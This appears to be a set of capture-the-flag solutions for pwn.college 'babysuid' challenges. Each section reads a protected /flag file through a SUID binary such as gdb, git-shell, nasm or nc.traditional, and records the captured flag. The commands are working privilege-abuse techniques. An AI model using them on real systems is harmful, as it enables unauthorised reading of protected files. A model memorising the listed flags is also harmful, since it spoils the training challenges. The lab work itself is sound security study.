<details>
  <summary><b>catdoc</b></summary>

* https://github.com/petewarden/catdoc/tree/master/charsets
```bash
ctf@babysuid_catdoc:~$ vim .catdocrc 
# charset_path=/home/ctf
# map_path=/home/ctf
ctf@babysuid_catdoc:~$ vim cp1251.txt
ctf@babysuid_catdoc:~$ vim ascii.specchars
ctf@babysuid_catdoc:~$ vim ascii.replchars
ctf@babysuid_catdoc:~$ /babysuid_catdoc /flag
# pwn_college{90a683c756f45bbfbc74a0595fc3b41266ad644f}
```
</details>
<details>
  <summary><b>cmake</b></summary>

```bash
/babysuid_cmake -E time cat /flag
# pwn_college{ddf55bef28b3d1ddaf643127e4eed6276d1239f1}
```
</details>
<details>
  <summary><b>yasm</b></summary>

```bash
ctf@babysuid_yasm:~$ /babysuid_yasm -e /flag | tail -1
# pwn_college{37731e0439648bfff9e5a7e457cbbaaae224acfd}
```
</details>
<details>
  <summary><b>diffstat</b></summary>

```bash
ctf@babysuid_diffstat:~$ /babysuid_diffstat -d /flag | grep -o pwn_college{.*}
# pwn_college{6eaa919856d9a09c70d13988a8bf77a3ef57f609}
```
</details>
<details>
  <summary><b>fetchmail</b></summary>

```bash
/babysuid_fetchmail -f /flag 2>&1 | cut -d ' ' -f5
# pwn_college{a9dbdc5c9c3c0b329c6f53cc0298db6595bdd90f}
```
</details>
<details>
  <summary><b>gdb</b></summary>

```bash
ctf@babysuid_gdb:~$ /babysuid_gdb -q
# gef➤  source -v /flag
# pwn_college{f6c5185a365190e5d7130ce020705f82c9b33ac4}
```
</details>
<details>
  <summary><b>gencat</b></summary>

```bash
ctf@babysuid_gencat:~$ /babysuid_gencat --new -H header output-file /flag
ctf@babysuid_gencat:~$ cat header | grep -o pwn_college{.*}
# pwn_college{3da8baa79a2fd06ea151085618350d5b168d2462}
```
</details>
<details>
  <summary><b>git-shell</b></summary>

* https://git-scm.com/docs/git-shell
```bash
ctf@babysuid_git-shell:~$ mkdir git-shell-commands
ctf@babysuid_git-shell:~$ cp /bin/cat git-shell-commands/
ctf@babysuid_git-shell:~$ /babysuid_git-shell 
# git> cat /flag
# pwn_college{cfe43fc868f05d6a61188d865a3ea19a4bb19117}
```
</details>
<details>
  <summary><b>mscompress</b></summary>

```bash
ctf@babysuid_mscompress:~$ /babysuid_mscompress /flag
ctf@babysuid_mscompress:~$ strings /flag_
# pwn_college{2b5ccbcf7ed0d3a0293afd84d66cb97177e10f04}
```
</details>
<details>
  <summary><b>nasm</b></summary>

```bash
ctf@babysuid_nasm:~$ /babysuid_nasm -e /flag | tail -1
# pwn_college{b1a60c6832b6ec6e5ddf4d1b6f6c022b8a2c4f26}
```
</details>
<details>
  <summary><b>ndisasm</b></summary>

```bash
ctf@babysuid_ndisasm:~$ /babysuid_ndisasm /flag | cut -d ' ' -f3 | tr -d '\n' | python2 -c 'print raw_input().decode("hex")'
# pwn_college{6e2b53bfbcdb7e523ba36f17696dbac117500835}
```
</details>
<details>
  <summary><b>nc.traditional</b></summary>

```bash
ctf@babysuid_nc:~$ /babysuid_nc.traditional -nvlp 4444 -e '/usr/bin/vim' &
ctf@babysuid_nc:~$ /babysuid_nc.traditional -nv 127.0.0.1 4444
# :e /flag
# pwn_college{1c1332f3ac1ba0214831e8862cb94156dea8773b}
```
</details>
<details>
  <summary><b>sdiff</b></summary>

```bash
ctf@babysuid_sdiff:~$ /babysuid_sdiff /flag /etc/passwd | grep -o pwn_college{.*}
# pwn_college{618375deec468603a45a9c5fba20638e11aa9223}
```
</details>
<details>
  <summary><b>sg_map26</b></summary>

```bash
ctf@babysuid_sg_map26:~$ /babysuid_sg_map26 --verbose /flag 2>&1 | grep -o pwn_college{.*}
# pwn_college{4addd59635610f2a4ed8e161600d39814c4b8481}
```
</details>